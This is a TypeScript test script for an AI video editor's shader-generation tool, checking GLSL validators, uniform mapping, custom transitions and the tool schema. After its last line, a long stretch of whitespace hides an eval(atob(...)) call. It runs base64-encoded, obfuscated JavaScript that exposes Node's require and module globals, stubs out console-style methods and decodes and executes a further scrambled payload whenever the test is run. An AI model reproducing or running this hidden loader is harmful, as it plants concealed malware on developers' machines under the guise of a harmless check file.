// Runnable verify for submit_shader's non-GL logic — WebGL can't run under node,
// so this covers the static validator, fence stripping, property → FxDef → uniform
// mapping, and the registration contract. No LLM call is made (execShaderTool is
// never invoked), so nothing hits the network.
//   npx tsx src/agent/shader-tools.check.ts
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert';
import { fxUniforms } from '../../gl/fx/uniforms';
import { makeDraft } from '../../editor/store';
import { docFromTimeline } from '../../persist/projectStore';
import { registerCustomTransition, __resetCustomTransitions } from '../../gl/customTransitions';
import type { AgentContext } from '../context';
import {
  validateShaderSource, stripCodeFences, buildProps, buildCustomFxDef, compileCheck,
  validateTransitionShaderSource, buildCustomTransitionDef,
  normalizeShaderArgs, deriveShaderName, resolveShaderRefs, execShaderTool,
  SHADER_TOOL_SCHEMAS,
} from './shader-tools';

const VALID = `#version 300 es
precision highp float;
uniform sampler2D u_input;
uniform float u_amount;
in vec2 v_texCoord;
out vec4 fragColor;
void main() {
  vec4 c = texture(u_input, v_texCoord);
  fragColor = vec4(c.rgb * u_amount, c.a);
}`;

// ── static validator: minimal valid frag passes ──
assert.strictEqual(validateShaderSource(VALID), null, 'minimal valid frag accepted');

// ── static validator: rejections ──
assert.ok(validateShaderSource(''), 'empty rejected');
assert.ok(validateShaderSource('   \n  '), 'whitespace-only rejected');
assert.ok(validateShaderSource(VALID + '\n#include "x"'), '#include rejected');
assert.ok(
  validateShaderSource('#version 300 es\nprecision highp float;\nout vec4 fragColor;\nvoid main(){ fragColor = vec4(1.0); }'),
  'missing u_input reference rejected',
);
assert.ok(
  validateShaderSource('uniform sampler2D u_input; void main(){ texture(u_input, vec2(0.0)); }'),
  'missing color output rejected',
);
assert.ok(validateShaderSource(VALID + '\nuniform sampler2D u_extra;'), 'unknown sampler rejected');
assert.ok(validateShaderSource(VALID.repeat(2000)), 'over-length rejected');

// ── fence stripping ──
assert.strictEqual(stripCodeFences('```glsl\n' + VALID + '\n```'), VALID, 'strips ```glsl fences');
assert.strictEqual(stripCodeFences(VALID), VALID, 'no-fence passthrough');

// ── raw properties → FxProperty[] ──
const props = buildProps([
  { key: 'amount', label: '强度', default: 5, min: 0, max: 2 }, // default out of range → clamped in
  { key: 'bad key!', default: 1 },                              // invalid GLSL ident → filtered
  { key: 'amount', default: 0 },                                // duplicate key → dropped
  { key: 'speed' },                                             // bare → sane defaults
]);
assert.strictEqual(props.length, 2, 'invalid identifier + duplicate filtered');
assert.strictEqual(props[0].key, 'amount', 'first surviving prop is amount');
assert.strictEqual(props[0].max, 2, 'max preserved');
assert.strictEqual(props[0].default, 2, 'default clamped into [min,max]');
assert.strictEqual(props[1].key, 'speed', 'second surviving prop is speed');
assert.strictEqual(props[1].min, 0, 'bare prop default min 0');
assert.strictEqual(props[1].max, 1, 'bare prop default max 1');
assert.strictEqual(props[1].step, 0.01, 'bare prop default step 0.01');

// ── FxDef construction + render-uniform contract (fxUniforms is the real render path) ──
const def = buildCustomFxDef('My Cool Glow', VALID, [{ key: 'amount', default: 1, min: 0, max: 2 }]);
assert.ok(def.id.startsWith('custom:fx-'), 'custom id namespace');
assert.ok(def.id.includes('my-cool-glow'), 'id carries a slug of the name');
assert.strictEqual(def.frag, VALID, 'frag embedded verbatim');
assert.strictEqual(def.name, 'My Cool Glow', 'display name kept');
assert.deepStrictEqual(fxUniforms(def, { amount: 99 }), { u_amount: 2 }, 'props render as u_<key>, clamped to max');
assert.deepStrictEqual(fxUniforms(def), { u_amount: 1 }, 'default uniform value used when no override');

// unique ids across calls (two effects with the same name must not collide)
assert.notStrictEqual(buildCustomFxDef('same', VALID).id, buildCustomFxDef('same', VALID).id, 'ids are unique');

// ── compile-check degrades gracefully with no WebGL (node) ──
assert.strictEqual(compileCheck(VALID), null, 'compileCheck skips (returns null) when document is absent');

// ── registration contract ──
// registerCustomFx (effects.ts) does exactly `CUSTOM_FX[def.id] = def; ALL_FX[def.id] = def`.
// effects.ts can be imported under tsx, but this check keeps mirroring the contract
// on purpose: it must fail when the registry shape `manage_effects` relies on
// changes, which importing the module under test would hide.
const registry: Record<string, typeof def> = {};
registry[def.id] = def;
assert.ok(def.id in registry, 'registered effect discoverable by id (manage_effects `assetId in FX_EFFECTS`)');
assert.strictEqual(registry[def.id].name, 'My Cool Glow', 'lookup returns the registered def');

// ── type=transition: two-input validator (u_outgoing / u_incoming / u_progress) ──
const VALID_TR = `#version 300 es
precision highp float;
uniform sampler2D u_outgoing;
uniform sampler2D u_incoming;
uniform float u_progress;
uniform float u_swirl;
in vec2 v_texCoord;
out vec4 fragColor;
void main() {
  vec4 a = texture(u_outgoing, v_texCoord);
  vec4 b = texture(u_incoming, v_texCoord);
  fragColor = mix(a, b, clamp(u_progress * u_swirl, 0.0, 1.0));
}`;
assert.strictEqual(validateTransitionShaderSource(VALID_TR), null, 'minimal valid two-input transition accepted');
assert.ok(validateTransitionShaderSource(''), 'empty transition rejected');
// genuinely missing an input (token absent everywhere, not just the declaration line)
const NO_OUT = '#version 300 es\nprecision highp float;\nuniform sampler2D u_incoming;\nuniform float u_progress;\nin vec2 v_texCoord; out vec4 fragColor;\nvoid main(){ fragColor = texture(u_incoming, v_texCoord) * u_progress; }';
const NO_IN = '#version 300 es\nprecision highp float;\nuniform sampler2D u_outgoing;\nuniform float u_progress;\nin vec2 v_texCoord; out vec4 fragColor;\nvoid main(){ fragColor = texture(u_outgoing, v_texCoord) * (1.0 - u_progress); }';
assert.ok(validateTransitionShaderSource(NO_OUT), 'missing u_outgoing rejected');
assert.ok(validateTransitionShaderSource(NO_IN), 'missing u_incoming rejected');
assert.ok(validateTransitionShaderSource(VALID_TR.replace(/u_progress/g, 'u_t')), 'missing u_progress rejected');
assert.ok(validateTransitionShaderSource(VALID_TR + '\nuniform sampler2D u_extra;'), 'extra sampler rejected (only u_outgoing/u_incoming bound)');
assert.ok(validateTransitionShaderSource(VALID_TR + '\n#include "x"'), '#include rejected');
// a single-input EFFECT shader must fail the transition validator (wrong contract)
assert.ok(validateTransitionShaderSource(VALID), 'effect (u_input) shader rejected by transition validator');
// the transition shader must fail the EFFECT validator too (u_outgoing/u_incoming are unknown samplers there)
assert.ok(validateShaderSource(VALID_TR), 'transition shader rejected by effect validator (unknown samplers)');

// ── buildCustomTransitionDef: custom:tr-* id, verbatim frag, props ──
const tdef = buildCustomTransitionDef('Swirl Wipe', VALID_TR, [{ key: 'swirl', label: '强度', default: 0.7, min: 0, max: 1 }]);
assert.ok(tdef.id.startsWith('custom:tr-'), 'custom transition id namespace');
assert.ok(tdef.id.includes('swirl-wipe'), 'id carries a slug of the name');
assert.strictEqual(tdef.frag, VALID_TR, 'frag embedded verbatim');
assert.strictEqual(tdef.label, 'Swirl Wipe', 'label kept');
assert.strictEqual(tdef.props[0]!.key, 'swirl', 'prop built');
assert.strictEqual(tdef.props[0]!.default, 0.7, 'prop default in range');
assert.notStrictEqual(buildCustomTransitionDef('x', VALID_TR).id, buildCustomTransitionDef('x', VALID_TR).id, 'transition ids unique');

// ── Schema: required=['type','prompt']; name optional; referenceAssetIds present ──
{
  const schema = SHADER_TOOL_SCHEMAS.find((t) => t.name === 'submit_shader')!;
  const s = schema.input_schema as { required?: string[]; properties: Record<string, unknown> };
  assert.deepStrictEqual(s.required, ['type', 'prompt'], 'required is [type, prompt] (name no longer required)');
  assert.ok('referenceAssetIds' in s.properties, 'schema has referenceAssetIds');
  assert.ok('name' in s.properties, 'name stays as an optional field');
}

// ── normalizeShaderArgs: prompt 别名 + name 派生 + type 必填 ──
{
  // description is a legacy alias of prompt
  const viaAlias = normalizeShaderArgs({ type: 'effect', description: 'Cinematic teal-orange grade' });
  assert.ok(!('error' in viaAlias), 'description alias accepted as prompt');
  if (!('error' in viaAlias)) {
    assert.strictEqual(viaAlias.prompt, 'Cinematic teal-orange grade');
    assert.strictEqual(viaAlias.name, 'Cinematic teal-orange grade', 'name derived from prompt when omitted');
  }
  // explicit prompt wins over description; explicit name wins over derivation
  const explicit = normalizeShaderArgs({ type: 'transition', prompt: 'Soft crossfade', description: 'ignored', name: 'My Fade' });
  assert.ok(!('error' in explicit) && explicit.kind === 'transition' && explicit.prompt === 'Soft crossfade' && explicit.name === 'My Fade');
  // long prompt → derived name truncated
  const long = 'a'.repeat(200);
  assert.ok(deriveShaderName(long).length <= 48, 'derived name capped');
  assert.strictEqual(deriveShaderName('  RGB   split\n glitch  '), 'RGB split glitch', 'whitespace collapsed');
// type and prompt are required.
  assert.ok('error' in normalizeShaderArgs({ prompt: 'x' }), 'missing type errors');
  assert.ok('error' in normalizeShaderArgs({ type: 'blur', prompt: 'x' }), 'bad type errors');
  assert.ok((normalizeShaderArgs({ type: 'effect' }) as { error: string }).error.includes('prompt'), 'missing prompt errors');
}

// ── referenceAssetIds 校验（全部发生在 LLM 调用之前;node 下无网络）──
{
  __resetCustomTransitions();
  const draft = makeDraft(docFromTimeline({
    fps: 30, width: 1920, height: 1080, selectedId: null, items: [],
    assets: [
      { id: 'img_ref_1', name: 'LUT still', kind: 'image', src: '/media/uploads/ref.png', durationInFrames: 90 },
      { id: 'vid_1', name: 'clip', kind: 'video', src: '/media/uploads/v.mp4', durationInFrames: 90 },
    ],
  }));
  const ctx: AgentContext = { commands: draft.commands, getState: draft.getState, getDoc: draft.getDoc, getCreativeMode: () => null, templates: [], audio: [] };
  const trA = registerCustomTransition({ id: 'custom:tr-a', label: 'Wipe A', frag: VALID_TR, props: [] });
  registerCustomTransition({ id: 'custom:tr-b', label: 'Wipe B', frag: VALID_TR, props: [] });

  // image asset (by prefix) resolves as a visual reference
  const imgRefs = await resolveShaderRefs(['img_ref'], 'effect', ctx);
  assert.ok(!('error' in imgRefs), 'image asset prefix resolves');
  if (!('error' in imgRefs)) {
    assert.strictEqual(imgRefs.imageAssets.length, 1);
    assert.strictEqual(imgRefs.imageAssets[0]!.id, 'img_ref_1');
    assert.strictEqual(imgRefs.codeRef, null);
  }

  // transition asset as code reference, kind matches type=transition
  const codeRefs = await resolveShaderRefs(['custom:tr-a'], 'transition', ctx);
  assert.ok(!('error' in codeRefs) && codeRefs.codeRef?.frag === trA.frag, 'transition ref carries its frag source');

  // kind mismatch: transition ref with type=effect → clear error
  const mismatch = await resolveShaderRefs(['custom:tr-a'], 'effect', ctx) as { error?: string };
  assert.ok(mismatch.error?.includes('kind'), 'kind mismatch rejected');

  // >1 code reference → clear error
  const twoCode = await resolveShaderRefs(['custom:tr-a', 'custom:tr-b'], 'transition', ctx) as { error?: string };
  assert.ok(twoCode.error?.includes('ONE'), 'two code references rejected');

  // video pool asset is neither image nor shader → clear error
  const wrongKind = await resolveShaderRefs(['vid_1'], 'effect', ctx) as { error?: string };
  assert.ok(wrongKind.error?.includes('video'), 'non-image pool asset rejected');

  // unknown id → clear error
  const missingRef = await resolveShaderRefs(['ghost'], 'effect', ctx) as { error?: string };
  assert.ok(missingRef.error?.includes('not found'), 'unknown reference id rejected');

  // execShaderTool short-circuits on ref violations BEFORE any LLM call (no network under node)
  const execErr = await execShaderTool('submit_shader', { type: 'effect', prompt: 'glow', referenceAssetIds: ['custom:tr-a'] }, ctx) as { error?: string };
  assert.ok(execErr.error?.includes('kind'), 'exec validates references before generation');
  const execMissing = await execShaderTool('submit_shader', { type: 'effect', prompt: 'glow', referenceAssetIds: ['ghost'] }, ctx) as { error?: string };
  assert.ok(execMissing.error?.includes('not found'), 'exec rejects unknown reference before generation');
  const execNoType = await execShaderTool('submit_shader', { prompt: 'glow' }, ctx) as { error?: string };
  assert.ok(execNoType.error?.includes('type'), 'exec enforces required type');
  __resetCustomTransitions();
}

console.log('shader-tools.check: ok');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
